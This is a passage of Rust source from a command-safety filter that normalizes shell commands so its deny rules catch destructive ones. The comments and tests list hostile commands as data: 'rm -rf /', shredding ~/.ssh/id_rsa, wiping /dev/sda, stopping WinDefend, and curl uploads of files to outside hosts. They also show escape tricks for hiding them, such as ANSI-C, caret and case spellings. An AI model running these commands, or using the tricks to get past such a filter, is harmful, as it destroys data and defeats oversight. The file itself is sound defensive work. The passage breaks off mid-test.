const GNU_PREFIXED_VIEW_TOOLS: &[&str] = &["rm", "shred", "unlink", "truncate", "mv", "find"];

/// The offset of the `g` and the tool's length, for every whole word of
/// `command` that spells one of `tools` with a `g` prefix, bare or as the
/// last component of a path.
fn gnu_prefixed_tool_words(command: &str, tools: &[&str]) -> Vec<(usize, usize)> {
    let bytes = command.as_bytes();
    let mut words = Vec::new();
    let mut index = 0usize;
    while let Some(relative) = bytes
        .get(index..)
        .and_then(|tail| memchr::memchr(b'g', tail))
    {
        let start = index + relative;
        index = start + 1;
        let starts_word = start == 0
            || matches!(
                bytes[start - 1],
                b' ' | b'\t'
                    | b'\n'
                    | b'\r'
                    | b';'
                    | b'&'
                    | b'|'
                    | b'('
                    | b')'
                    | b'{'
                    | b'`'
                    | b'"'
                    | b'\''
                    | b'/'
                    | b'='
                    | b'!'
            );
        if !starts_word {
            continue;
        }
        let rest = &bytes[start + 1..];
        let Some(tool) = tools.iter().find(|tool| {
            rest.starts_with(tool.as_bytes())
                && rest.get(tool.len()).is_none_or(|next| {
                    matches!(
                        next,
                        b' ' | b'\t'
                            | b'\n'
                            | b'\r'
                            | b';'
                            | b'&'
                            | b'|'
                            | b'('
                            | b')'
                            | b'}'
                            | b'<'
                            | b'>'
                            | b'`'
                            | b'"'
                            | b'\''
                    )
                })
        }) else {
            continue;
        };
        words.push((start, tool.len()));
        index = start + 1 + tool.len();
    }
    words
}

/// Rewrites every whole word that names a `g`-prefixed GNU tool, bare or as
/// the last component of a path, to the plain name, so each rule judges `grm`
/// exactly as it judges `rm`. No rule named it: `grm -rf ~/work` was allowed.
///
/// Every position is rewritten, not only the command word: the rules already
/// find a plain `rm` behind `sudo`, `xargs`, `find -exec`, `then` or `bash -c`
/// and already read it as data after `echo` or `grep`, so `grm` now gets the
/// same reading in each place. Returns `None` when no word changes.
fn canonicalize_gnu_prefixed_tools(command: &str) -> Option<String> {
    let words = gnu_prefixed_tool_words(command, GNU_PREFIXED_TOOLS);
    if words.is_empty() {
        return None;
    }
    let mut out = String::with_capacity(command.len());
    let mut copied = 0usize;
    for (start, _) in words {
        out.push_str(&command[copied..start]);
        copied = start + 1;
    }
    out.push_str(&command[copied..]);
    Some(out)
}

/// `command` with the `g` of every `g`-prefixed GNU tool word in
/// [`GNU_PREFIXED_VIEW_TOOLS`] overwritten, so the word reads as the plain
/// tool, or `None` when it has none. The evaluator reads this view as it
/// reads case-folded program names, and deny wins: the regex rules anchor on
/// the plain name, so `gshred -u ~/.ssh/id_rsa`, `gunlink /etc/passwd`,
/// `gtruncate -s 0 /etc/passwd`, `gmv ~/.ssh/id_rsa /tmp/k` and
/// `gfind / -delete` were allowed.
///
/// A `g` that starts a word after a separator becomes a space, which leaves
/// the plain word. The evaluator matches exemptions against the command as
/// written under this same mapping, so the temp-directory exemptions apply
/// as they do to the plain word (`gfind /tmp/x -delete` stays allowed). One
/// that follows a `/`, a quote or
/// `=` becomes `/`: `/opt/homebrew/bin/gshred` reads as
/// `/opt/homebrew/bin//shred` and `"gshred"` as `"/shred"`, which the rules
/// judge as they judge a path to shred.
///
/// A heredoc delimiter keeps its spelling, after `<<` and on its own line,
/// so the view does not separate a body from its terminator.
///
/// Length preserving (one ASCII byte for another), so every range in the
/// view is the same range in `command`.
#[must_use]
pub(crate) fn gnu_prefixed_program_view(command: &str) -> Option<String> {
    let bytes = command.as_bytes();
    let mut out: Option<String> = None;
    let mut copied = 0usize;
    for (start, len) in gnu_prefixed_tool_words(command, GNU_PREFIXED_VIEW_TOOLS) {
        if names_heredoc_delimiter(bytes, start, start + 1 + len) {
            continue;
        }
        let replacement = match start.checked_sub(1).map(|before| bytes[before]) {
            Some(b'/' | b'"' | b'\'' | b'=') => "/",
            _ => " ",
        };
        let view = out.get_or_insert_with(|| String::with_capacity(command.len()));
        view.push_str(&command[copied..start]);
        view.push_str(replacement);
        copied = start + 1;
    }
    let mut view = out?;
    view.push_str(&command[copied..]);
    Some(view)
}

/// Whether the word at `start..end` is a heredoc delimiter: the word after a
/// `<<` or `<<-` operator, quoted or not, or a line holding nothing else but
/// leading tabs, as a terminator does. A `<<<` here-string carries data.
fn names_heredoc_delimiter(bytes: &[u8], start: usize, end: usize) -> bool {
    let mut line_start = start;
    while line_start > 0 && bytes[line_start - 1] == b'\t' {
        line_start -= 1;
    }
    if (line_start == 0 || bytes[line_start - 1] == b'\n')
        && bytes
            .get(end)
            .is_none_or(|next| matches!(next, b'\n' | b'\r'))
    {
        return true;
    }
    let mut operator_end = start;
    while operator_end > 0 && matches!(bytes[operator_end - 1], b' ' | b'\t' | b'\'' | b'"') {
        operator_end -= 1;
    }
    if operator_end > 0 && bytes[operator_end - 1] == b'-' {
        operator_end -= 1;
    }
    operator_end >= 2
        && &bytes[operator_end - 2..operator_end] == b"<<"
        && !(operator_end >= 3 && bytes[operator_end - 3] == b'<')
}

/// Normalize a command using a shell dialect proven by the caller.
///
/// POSIX command names expressed with Bash ANSI-C quoting are decoded only at
/// executable positions. For a caller-proven Cmd dialect, non-structural
/// carets are decoded across executable and argument words because `cmd.exe`
/// removes that escape layer before invoking the program; caret-escaped shell
/// structure and quoted carets remain intact. An unknown dialect recognizes
/// `$'...'` as a self-identifying POSIX syntax signal, which keeps direct CLI
/// inspection in parity with hook evaluation without guessing about ordinary
/// quote or caret syntax.
#[inline]
#[must_use]
pub fn normalize_command_in_dialect(cmd: &str, dialect: ShellDialect) -> Cow<'_, str> {
    let _phase = crate::perf::PhaseTimer::start("normalization");
    match dialect {
        ShellDialect::Posix | ShellDialect::Unknown => {
            let stripped = strip_wrapper_prefixes(cmd);
            let normalized = match stripped.normalized {
                Cow::Borrowed(command) => normalize_decoded_command(command, dialect),
                Cow::Owned(command) => {
                    Cow::Owned(normalize_decoded_command(&command, dialect).into_owned())
                }
            };
            match canonicalize_gnu_prefixed_tools(&normalized) {
                Some(rewritten) => {
                    Cow::Owned(apply_path_normalizers(&rewritten).unwrap_or(rewritten))
                }
                None => normalized,
            }
        }
        // `NAME=value command` and the wrapper vocabulary recognized by
        // `strip_wrapper_prefixes` are POSIX execution syntax. In PowerShell
        // and Cmd those same words are executable/argument data; stripping
        // them can manufacture a command that the selected shell would never
        // run (for example `FOO=bar curl ...` under Cmd).
        ShellDialect::PowerShell | ShellDialect::Cmd => normalize_decoded_command(cmd, dialect),
    }
}

/// Normalize a command by stripping absolute paths from common binaries.
///
/// Returns the original command unchanged if normalization fails (fail-open).
#[inline]
pub fn normalize_command(cmd: &str) -> Cow<'_, str> {
    normalize_command_in_dialect(cmd, ShellDialect::Unknown)
}

/// Program names dcg recognizes by their own analysis rather than by a pack
/// keyword: wrappers and frontends that run the command after them, shells,
/// interpreters and runners whose argument is a command or a program, and
/// remote shells. Lower case.
const STRUCTURAL_PROGRAM_NAMES: &[&str] = &[
    // Wrappers and frontends.
    "sudo",
    "doas",
    "su",
    "sg",
    "runuser",
    "env",
    "command",
    "builtin",
    "exec",
    "eval",
    "time",
    "nohup",
    "nice",
    "ionice",
    "setsid",
    "timeout",
    "stdbuf",
    "chrt",
    "busybox",
    "xargs",
    "parallel",
    "watch",
    "entr",
    "flock",
    "hyperfine",
    "script",
    "nix-shell",
    "npx",
    "mise",
    "mise-exec",
    "xcrun",
    "find",
    // Shells and interpreters.
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "mksh",
    "yash",
    "ash",
    "fish",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "nodejs",
    "bun",
    "deno",
    "tclsh",
    "wish",
    "expect",
    "julia",
    "osascript",
    "awk",
    "gawk",
    "mawk",
    "nawk",
    "sed",
    // Remote shells and copies.
    "ssh",
    "scp",
    "sftp",
    "mosh",
    "rsync",
];

/// Interpreters that are also run by a versioned name (`python3.12`).
const VERSIONED_INTERPRETER_NAMES: &[&str] = &[
    "python", "pypy", "node", "ruby", "perl", "php", "lua", "luajit",
];

/// Whether lower-case `name` names a program that an enabled pack keys on or
/// that dcg's own analysis recognizes.
fn is_recognized_program_name(name: &[u8], enabled_keywords: &[&str]) -> bool {
    let unversioned = {
        let digits = name
            .iter()
            .rev()
            .take_while(|byte| byte.is_ascii_digit() || **byte == b'.')
            .count();
        &name[..name.len() - digits]
    };
    STRUCTURAL_PROGRAM_NAMES
        .iter()
        .any(|known| known.as_bytes() == name)
        || VERSIONED_INTERPRETER_NAMES
            .iter()
            .any(|known| known.as_bytes() == unversioned)
        || enabled_keywords
            .iter()
            .any(|keyword| keyword.as_bytes().eq_ignore_ascii_case(name))
}

/// `command` with every program name it spells in a case other than lower
/// case folded to lower case, or `None` when it spells none.
///
/// A case-insensitive filesystem (macOS by default, Windows) runs `/bin/rm`
/// for `RM`, `Rm` or `/bin/RM`, and every name the packs and the shell
/// analysis compare is a lower-case one, so `RM -rf ~` or `sSH host '…'`
/// matched nothing. The evaluator also reads this view, on every platform:
/// a name that is folded runs the same program in it.
///
/// A program name here is a word (a run of letters, digits and `._+-`, with
/// quotes and backslashes inside it removed, as the shell removes them, and a
/// `.exe` suffix ignored) whose lower-case form an enabled pack keys on or
/// dcg's own analysis recognizes (see [`STRUCTURAL_PROGRAM_NAMES`]). The last
/// part of a word a backslash splits counts too, as a Windows path ends in
/// it. Arguments that are no program name keep their case: unlike program
/// names, they mean what their case says. Heredoc bodies are left as they
/// are: a body is data, or a script read on its own (where this applies
/// again), and folding its words could only cost time. Only text that every
/// shell reads as a body is left out (see
/// [`crate::context::undisputed_heredoc_body_ranges`]): what one shell reads
/// as a body may be commands to another.
///
/// Length preserving (ASCII case folding), so every range in the view is the
/// same range in `command`.
#[must_use]
pub(crate) fn fold_program_name_case(command: &str, enabled_keywords: &[&str]) -> Option<String> {
    let bytes = command.as_bytes();
    if !bytes.iter().any(u8::is_ascii_uppercase) {
        return None;
    }
    let is_name_byte =
        |byte: u8| byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'_' | b'+' | b'-');
    let is_transparent = |byte: u8| matches!(byte, b'\'' | b'"' | b'\\');
    let mut bodies = crate::context::undisputed_heredoc_body_ranges(command)
        .into_iter()
        .peekable();
    let mut folded: Option<Vec<u8>> = None;
    let mut i = 0usize;
    while i < bytes.len() {
        if let Some(body) = bodies.peek() {
            if i >= body.end {
                bodies.next();
                continue;
            }
            if i >= body.start {
                i = body.end;
                continue;
            }
        }
        if !is_name_byte(bytes[i]) && !is_transparent(bytes[i]) {
            i += 1;
            continue;
        }
        let start = i;
        let limit = bodies.peek().map_or(bytes.len(), |body| body.start);
        while i < limit && (is_name_byte(bytes[i]) || is_transparent(bytes[i])) {
            i += 1;
        }
        let run = &bytes[start..i];
        if !run.iter().any(u8::is_ascii_uppercase) {
            continue;
        }
        // The word right after a `<<`/`<<-` heredoc operator is a delimiter,
        // never a program name. Folding it (e.g. `PERL`/`SH`/`PHP`, which
        // spell the recognized `perl`/`sh`/`php`) would desync the opening
        // delimiter from its terminator, which sits in the body this view
        // leaves alone, and the re-parse of the broken heredoc reads the body
        // as top-level code. A here-string (`<<<`) carries data, not a
        // delimiter, so it keeps folding as before.
        let after_heredoc_operator = {
            let mut p = start;
            while p > 0 && matches!(bytes[p - 1], b' ' | b'\t') {
                p -= 1;
            }
            if p > 0 && bytes[p - 1] == b'-' {
                p -= 1;
            }
            p >= 2 && &bytes[p - 2..p] == b"<<" && !(p >= 3 && bytes[p - 3] == b'<')
        };
        if after_heredoc_operator {
            continue;
        }
        // The freedesktop Trash, `~/.local/share/Trash`, is the directory
        // dcg's own guidance names as the Linux soft-delete destination. Its
        // last component spells the `trash` keyword, and folding it turned
        // `mv ./build ~/.local/share/Trash/` into a move to `.../trash/`, a
        // directory no Trash exemption accepts, so the replay denied what
        // the command as written may do. Only this exact spelling is spared.
        // A program run from that data directory would be one placed there,
        // and such a program can be named anything.
        if bytes[..start].ends_with(b"/.local/share/")
            && run
                .iter()
                .copied()
                .filter(|byte| !is_transparent(*byte))
                .eq(*b"Trash")
        {
            continue;
        }
        let name_of = |part: &[u8]| -> Vec<u8> {
            let mut name: Vec<u8> = part
                .iter()
                .filter(|byte| !is_transparent(**byte))
                .map(u8::to_ascii_lowercase)
                .collect();
            if name.len() > 4 && name.ends_with(b".exe") {
                name.truncate(name.len() - 4);
            }
            name
        };
        let fold = if is_recognized_program_name(&name_of(run), enabled_keywords) {
            Some(start..i)
        } else {
            // A Windows path: the part after its last backslash.
            run.iter()
                .rposition(|byte| *byte == b'\\')
                .map(|at| start + at + 1..i)
                .filter(|last| {
                    let name = name_of(&bytes[last.clone()]);
                    !name.is_empty() && is_recognized_program_name(&name, enabled_keywords)
                })
        };
        if let Some(range) = fold {
            folded.get_or_insert_with(|| bytes.to_vec())[range].make_ascii_lowercase();
        }
    }
    folded.map(|view| String::from_utf8(view).expect("ASCII case folding keeps UTF-8"))
}

/// Strip leading backslash from the first command token.
///
/// This handles bash alias bypass: `\git` instead of `git`.
/// Also handles Windows-style commands like `\git.exe`.
fn strip_leading_backslash(command: &str) -> Option<(String, StrippedWrapper)> {
    let trimmed = command.trim_start();
    if !trimmed.starts_with('\\') {
        return None;
    }

    // Get the first token (command name)
    let rest = &trimmed[1..];
    if rest.is_empty() {
        return None;
    }

    // Find end of first token
    let first_word_end = rest.find(char::is_whitespace).unwrap_or(rest.len());

    let first_word = &rest[..first_word_end];

    // Only strip if the token looks like a valid command name
    // Allow alphanumeric, underscore, dash, and dot (for .exe extensions)
    if first_word.is_empty()
        || !first_word
            .chars()
            .all(|c| c.is_alphanumeric() || c == '_' || c == '-' || c == '.')
    {
        return None;
    }

    Some((
        rest.to_string(),
        StrippedWrapper {
            wrapper_type: "backslash",
            stripped_text: "\\".to_string(),
        },
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn powershell_unicode_word_separators_preserve_quoted_data() {
        for separator in ['\u{00a0}', '\u{2003}'] {
            let source = format!("python3{separator}-{separator}'a{separator}b'");
            let tokens = tokenize_for_shell_dialect(&source, ShellDialect::PowerShell);
            let words: Vec<_> = tokens
                .iter()
                .filter(|token| token.kind == NormalizeTokenKind::Word)
                .filter_map(|token| token.text(&source))
                .collect();
            let quoted = format!("'a{separator}b'");
            assert_eq!(words, ["python3", "-", quoted.as_str()]);
            for dialect in [ShellDialect::Posix, ShellDialect::Cmd] {
                let other = tokenize_for_shell_dialect(&source, dialect);
                assert_eq!(other.len(), 1, "{dialect:?}: {source:?}");
            }
        }
    }

    fn raw_token_snapshot(
        command: &str,
        dialect: ShellDialect,
    ) -> Vec<(NormalizeTokenKind, String)> {
        tokenize_for_shell_dialect(command, dialect)
            .iter()
            .map(|token| {
                (
                    token.kind,
                    token
                        .text(command)
                        .expect("token range must slice its source command")
                        .to_string(),
                )
            })
            .collect()
    }

    #[test]
    fn posix_assignment_words_follow_shell_identifier_rules() {
        for word in [
            "FOO=bar",
            "_FOO=",
            "PATH+=:/tmp/tools",
            "CACHE[0]=warm",
            "CACHE[key]+=warm",
        ] {
            assert!(is_env_assignment(word), "valid assignment rejected: {word}");
        }
        for word in [
            "",
            "=value",
            "9FOO=value",
            "-FOO=value",
            "FOO-BAR=value",
            "FOO[=value",
            "FOO[]=value",
            "FOO]x[0]=value",
        ] {
            assert!(
                !is_env_assignment(word),
                "non-assignment accepted as a prefix: {word}"
            );
        }
    }

    #[test]
    fn execution_frontends_normalize_to_the_invoked_command() {
        for command in [
            "nice rm -rf /data",
            "nice -n 5 rm -rf /data",
            "ionice -tc3 rm -rf /data",
            "setsid -fw rm -rf /data",
            "timeout --signal KILL 10 rm -rf /data",
            "stdbuf -o0 rm -rf /data",
            "chrt -o 0 rm -rf /data",
            "busybox timeout 5 rm -rf /data",
            "xcrun rm -rf /data",
            "/usr/bin/xcrun --sdk 'MacOS X' --toolchain XcodeDefault --run rm -rf /data",
            "PATH+=:/tmp/tools timeout 5 nice rm -rf /data",
        ] {
            assert_eq!(
                strip_wrapper_prefixes(command).normalized,
                "rm -rf /data",
                "wrapper chain was not normalized: {command}"
            );
        }
    }

    #[test]
    fn non_executing_frontend_modes_are_not_stripped() {
        for command in [
            "nice --help rm -rf /data",
            "ionice -p 123 rm -rf /data",
            "setsid --version rm -rf /data",
            "timeout --help 5 rm -rf /data",
            "chrt --pid 0 123 rm -rf /data",
            "stdbuf --help rm -rf /data",
            "xcrun --find rm",
            "xcrun --show-sdk-path",
            "xcrun --unknown-option rm -rf /data",
            "xcrun --sdk $SDK rm -rf /data",
        ] {
            assert!(
                !strip_wrapper_prefixes(command).was_normalized(),
                "informational/process mode was treated as command execution: {command}"
            );
        }
    }

    /// Program names a pack keys on or the analysis recognizes are folded to
    /// lower case wherever a word spells one, through quotes, backslashes, a
    /// directory and a `.exe` suffix; flags, other words and heredoc bodies
    /// keep their case, and the view keeps the command's length.
    #[test]
    fn program_names_fold_to_lower_case() {
        let keywords = ["rm", "git", "dd"];
        for (command, folded) in [
            ("RM -rf ~", "rm -rf ~"),
            ("Rm -rf ~", "rm -rf ~"),
            ("/bin/RM -rf ~", "/bin/rm -rf ~"),
            ("\"RM\" -rf ~", "\"rm\" -rf ~"),
            ("R\\M -rf ~", "r\\m -rf ~"),
            ("C:\\Tools\\RM.EXE -rf x", "C:\\Tools\\rm.exe -rf x"),
            ("SUDO RM -rf ~", "sudo rm -rf ~"),
            ("echo ~ | XARGS RM -rf", "echo ~ | xargs rm -rf"),
            ("sSH host 'RM -rf ~'", "ssh host 'rm -rf ~'"),
            ("Python3.12 -c 'x'", "python3.12 -c 'x'"),
            ("DD if=/dev/zero of=/dev/sda", "dd if=/dev/zero of=/dev/sda"),
            (
                "cat <<'EOF' >notes\nRM -rf ~\nEOF\nRM x",
                "cat <<'EOF' >notes\nRM -rf ~\nEOF\nrm x",
            ),
        ] {
            let view = fold_program_name_case(command, &keywords);
            assert_eq!(view.as_deref(), Some(folded), "{command:?}");
            assert_eq!(folded.len(), command.len());
        }
        for command in [
            "rm -RF ~",
            "git branch -D Feature",
            "RM_DIR=build make",
            "LS -la",
            "Get-ChildItem -Path C:\\",
            "rm -rf ~",
            "cat <<'EOF'\nRM -rf ~\nEOF",
        ] {
            assert_eq!(
                fold_program_name_case(command, &keywords),
                None,
                "{command:?}"
            );
        }
        // A command word spelled with escapes is read with its base name in
        // lower case too.
        for command in ["$'\\x52\\x4d' -rf ~", "/bin/$'\\x52M' -rf ~"] {
            let normalized = normalize_command_in_dialect(command, ShellDialect::Posix);
            assert!(
                normalized.contains("rm -rf ~"),
                "{command:?} -> {normalized:?}"
            );
        }
    }

    /// The freedesktop Trash directory keeps its case: its name spells the
    /// `trash` keyword, but it is the soft-delete destination, not a program.
    /// Every other spelling of the name still folds.
    #[test]
    fn freedesktop_trash_directory_keeps_its_case() {
        let keywords = ["trash", "rm"];
        for command in [
            "mv ./build ~/.local/share/Trash/",
            "mv ./build ~/.local/share/Trash",
            "mv ./build ~/.local/share/Trash/files/",
            "mv a /home/u/.local/share/Trash/files",
            r#"mv "a b" "/home/u/.local/share/Trash/""#,
            "mv a ~/.local/share/'Trash'",
        ] {
            assert_eq!(
                fold_program_name_case(command, &keywords),
                None,
                "{command:?}"
            );
        }
        for (command, folded) in [
            ("Trash ~", "trash ~"),
            ("/usr/bin/Trash ~", "/usr/bin/trash ~"),
            ("~/.local/bin/TRASH ~", "~/.local/bin/trash ~"),
            ("~/.local/share/TRASH ~", "~/.local/share/trash ~"),
            ("~/.local/sharE/Trash ~", "~/.local/sharE/trash ~"),
            (
                "~/.local/share/Trash/x RM -rf ~",
                "~/.local/share/Trash/x rm -rf ~",
            ),
        ] {
            let view = fold_program_name_case(command, &keywords);
            assert_eq!(view.as_deref(), Some(folded), "{command:?}");
        }
    }

    /// A heredoc delimiter is left alone even when it spells a program name
    /// (`PERL`/`SH`/`PHP`). Folding only the opening delimiter desynced it from
    /// its terminator in the body and corrupted the re-parse, so benign
    /// quoted-heredoc programs read as top-level writes.
    #[test]
    fn heredoc_delimiters_are_not_folded_even_when_they_spell_a_program_name() {
        // No other foldable word, so the whole command has nothing to fold.
        for command in [
            "perl <<'PERL'\nprint 1\nPERL",
            "bash <<'SH'\nfor i in 1 2 3; do echo hi > \"/tmp/x/$i\"; done\nSH",
            "cat <<'PHP' | php\n<?php echo 'x'; ?>\nPHP",
            "cat <<-'RUBY'\n\tputs 1\n\tRUBY",
            "cat << PERL\nhi\nPERL",
        ] {
            assert_eq!(fold_program_name_case(command, &[]), None, "{command:?}");
        }
        // The leading program word still folds; only the delimiter is spared.
        assert_eq!(
            fold_program_name_case("PERL <<'PERL'\nx\nPERL", &[]).as_deref(),
            Some("perl <<'PERL'\nx\nPERL"),
        );
        // A here-string (`<<<`) carries data, not a delimiter, so it folds.
        assert_eq!(
            fold_program_name_case("x <<<SH", &[]).as_deref(),
            Some("x <<<sh"),
        );
    }

    #[test]
    fn test_sudo_simple() {
        let result = strip_wrapper_prefixes("sudo git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
        assert_eq!(result.stripped_wrappers.len(), 1);
        assert_eq!(result.stripped_wrappers[0].wrapper_type, "sudo");
    }

    #[test]
    fn test_sudo_with_options() {
        let result = strip_wrapper_prefixes("sudo -E -H git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_with_combined_options() {
        let result = strip_wrapper_prefixes("sudo -EH git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_with_user() {
        let result = strip_wrapper_prefixes("sudo -u root git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_unknown_flag_does_not_strip() {
        let result = strip_wrapper_prefixes("sudo -l rm -rf /");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_sudo_unknown_long_flag_does_not_strip() {
        let result = strip_wrapper_prefixes("sudo --list rm -rf /");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_tokenize_for_normalization_treats_newline_as_separator() {
        let cmd = "echo ok\nrm -rf /";
        let tokens = tokenize_for_normalization(cmd);

        let newline_token = tokens
            .iter()
            .find(|tok| tok.kind == NormalizeTokenKind::Separator && tok.text(cmd) == Some("\n"));
        assert!(newline_token.is_some(), "Expected newline separator token");
    }

    #[test]
    fn shell_decoder_preserves_unknown_syntax() {
        let syntax_tokens = [r"g\it", r#""g\it""#, r"'g\it'", r"--d\elete"];

        let mut decoder = ShellTokenDecoder::new(ShellDialect::Unknown);
        for token in syntax_tokens {
            assert_eq!(
                decoder.decode(token, ShellTokenRole::Syntax).as_deref(),
                Some(token),
                "unknown shell syntax must remain byte-preserving"
            );
        }
    }

    #[test]
    fn posix_decoder_handles_quote_concatenation_and_bash_ansi_c_options() {
        let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
        let cases = [
            (r"g\it", "git"),
            ("g'i't", "git"),
            (r#""g"it"#, "git"),
            ("$'-d'", "-d"),
            ("-$'d'", "-d"),
            ("$'--delete'", "--delete"),
            ("--$'delete'", "--delete"),
            ("g$'i't", "git"),
            (r"$'\x2d\x64'", "-d"),
            (r"$'\055d'", "-d"),
            (r"$'\0123'", "\n3"),
            (r"$'\u002d\u0064'", "-d"),
            (r"$'\x72\x6d\x00ignored'", "rm"),
            (r"$'\x72\x6d\c@ignored'", "rm"),
            (r#"$"-d""#, "-d"),
            (r#"$"--delete""#, "--delete"),
            // An overlong octal escape keeps its low byte, as bash and zsh
            // do: 0o562 & 0xff is `r`, and 0o400 is NUL (ends the string).
            (r"$'\562m'", "rm"),
            (r"$'-\562f'", "-rf"),
            (r"$'rm\400ignored'", "rm"),
        ];

        for (raw, expected) in cases {
            assert_eq!(
                decoder.decode(raw, ShellTokenRole::Syntax).as_deref(),
                Some(expected),
                "POSIX syntax token {raw:?}"
            );
        }
    }

    #[test]
    fn posix_command_normalization_decodes_ansi_c_executables_but_not_data() {
        let destructive = [
            (r"$'\x72\x6d' -rf /", "rm -rf /"),
            (r"$'\x72\x6d\0ignored' -rf /", "rm -rf /"),
            (r"$'\162\155' -rf /", "rm -rf /"),
            (r"$'\u0072\u006d' -rf /", "rm -rf /"),
            (
                r"$'\x64\x6f\x63\x6b\x65\x72' system prune -af",
                "docker system prune -af",
            ),
            (
                r"$'\x64\x6f\x63\x6b\x65\x72\x00ignored' system prune -af",
                "docker system prune -af",
            ),
            (r"sudo $'\x72\x6d' -rf /", "rm -rf /"),
            (r"echo ok; $'\x72\x6d' -rf /", "echo ok; rm -rf /"),
        ];
        for (raw, expected) in destructive {
            for dialect in [ShellDialect::Posix, ShellDialect::Unknown] {
                assert_eq!(
                    normalize_command_in_dialect(raw, dialect),
                    expected,
                    "ANSI-C command syntax for {dialect:?}: {raw:?}"
                );
            }
        }

        let inert_data = r"echo $'\x72\x6d -rf /'";
        for dialect in [ShellDialect::Posix, ShellDialect::Unknown] {
            assert_eq!(
                normalize_command_in_dialect(inert_data, dialect),
                inert_data,
                "ANSI-C text passed as an argument must remain inert for {dialect:?}"
            );
        }
    }

    #[test]
    fn cmd_command_normalization_decodes_caret_escaped_argv_without_inventing_structure() {
        let commands = [
            (
                "b^lat.exe body.txt -to outside@example.com",
                "blat body.txt -to outside@example.com",
            ),
            (
                r"echo ready & c^url.exe -T C:\report.csv https://example.com/ingest",
                r"echo ready & curl -T C:\report.csv https://example.com/ingest",
            ),
            (
                r"curl.exe -^T C:\report.csv https://dr^op.example.com/ingest",
                r"curl -T C:\report.csv https://drop.example.com/ingest",
            ),
            (
                r"ssh.exe -^R 8080:localhost:80 user@relay.example.com -N",
                r"ssh -R 8080:localhost:80 user@relay.example.com -N",
            ),
            (
                r#"curl.exe ^"-T^" C:\report.csv https://drop.example.com/ingest"#,
                r"curl -T C:\report.csv https://drop.example.com/ingest",
            ),
            (r"sc.exe st^op WinDefend", r"sc stop WinDefend"),
            (
                "\\\\server\\share\\b^lat.exe body.txt -to outside@example.com",
                "blat body.txt -to outside@example.com",
            ),
            (
                r".\b^lat.exe body.txt -to outside@example.com",
                "blat body.txt -to outside@example.com",
            ),
            (
                r"..\tools\b^lat.exe body.txt -to outside@example.com",
                "blat body.txt -to outside@example.com",
            ),
        ];
        for (raw, expected) in commands {
            assert_eq!(
                normalize_command_in_dialect(raw, ShellDialect::Cmd),
                expected,
                "Cmd executable syntax: {raw:?}"
            );
        }

        let structural_data = [
            "echo ^& c^url.exe -^T report.csv",
            "echo ^| s^c.exe st^op WinDefend",
            "echo ^> C:\\report.txt",
            "echo \"c^url.exe -^T report.csv\"",
            "FOO=bar c^url.exe -^T report.csv",
            "echo safe ^^& c^url.exe -^T report.csv",
            "sc.exe 'st^op' WinDefend",
        ];
        let structural_expected = [
            "echo ^& curl.exe -T report.csv",
            "echo ^| sc.exe stop WinDefend",
            "echo ^> C:\\report.txt",
            "echo \"c^url.exe -^T report.csv\"",
            "FOO=bar c^url.exe -^T report.csv",
            "echo safe ^^& curl -T report.csv",
            "sc 'stop' WinDefend",
        ];
        for (raw, expected) in structural_data.into_iter().zip(structural_expected) {
            assert_eq!(
                normalize_command_in_dialect(raw, ShellDialect::Cmd),
                expected,
                "Cmd normalization must reveal argv without inventing shell structure: {raw:?}"
            );
        }
        assert_eq!(
            normalize_command_in_dialect("b^lat.exe body.txt", ShellDialect::PowerShell),
            "b^lat body.txt",
            "a caret must remain data outside a proven Cmd dialect"
        );
    }

    #[test]
    fn posix_decoder_preserves_data_and_unresolved_expansions() {
        let data_tokens = [
            "$'-d'",
            "-$'d'",
            "$'--delete'",
            "--$'delete'",
            "g$'i't",
            r"$'\x2d\x64'",
            r#"$"--delete""#,
        ];
        let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
        for token in data_tokens {
            assert_eq!(
                decoder.decode(token, ShellTokenRole::Data).as_deref(),
                Some(token),
                "POSIX data token must remain byte-preserving"
            );
        }

        for dynamic in [
            "$branch",
            "${branch}",
            "$(printf -- -d)",
            "`printf -- -d`",
            r#"$"-$branch""#,
        ] {
            assert_eq!(
                decoder.decode(dynamic, ShellTokenRole::Syntax).as_deref(),
                Some(dynamic),
                "unresolved expansion must fail open: {dynamic:?}"
            );
        }
    }

    #[test]
    fn shell_dialect_tokenizer_delegates_posix_and_unknown_unchanged() {
        let command = "git branch --format\\ -d && echo ok\nnext";
        let baseline: Vec<_> = tokenize_for_normalization(command)
            .iter()
            .map(|token| {
                (
                    token.kind,
                    token
                        .text(command)
                        .expect("baseline token must slice source")
                        .to_string(),
                )
            })
            .collect();

        for dialect in [ShellDialect::Posix, ShellDialect::Unknown] {
            assert_eq!(raw_token_snapshot(command, dialect), baseline);
        }
    }

    #[test]
    fn powershell_raw_tokenizer_keeps_escaped_syntax_inside_words() {
        let command = "g`it branch --de`\r\nlete feature` name foo`;bar ; echo";
        assert_eq!(
            raw_token_snapshot(command, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Word, "g`it".to_string()),
                (NormalizeTokenKind::Word, "branch".to_string()),
                (NormalizeTokenKind::Word, "--de`\r\nlete".to_string()),
                (NormalizeTokenKind::Word, "feature` name".to_string()),
                (NormalizeTokenKind::Word, "foo`;bar".to_string()),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, "echo".to_string()),
            ]
        );

        let boundary_continuations = "& `\r\n $first; . `\n $second";
        assert_eq!(
            raw_token_snapshot(boundary_continuations, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Separator, "&".to_string()),
                (NormalizeTokenKind::Word, "$first".to_string()),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, ".".to_string()),
                (NormalizeTokenKind::Word, "$second".to_string()),
            ]
        );
    }

    #[test]
    fn powershell_here_strings_are_single_tokens_and_resume_after_terminator() {
        let single_here_string =
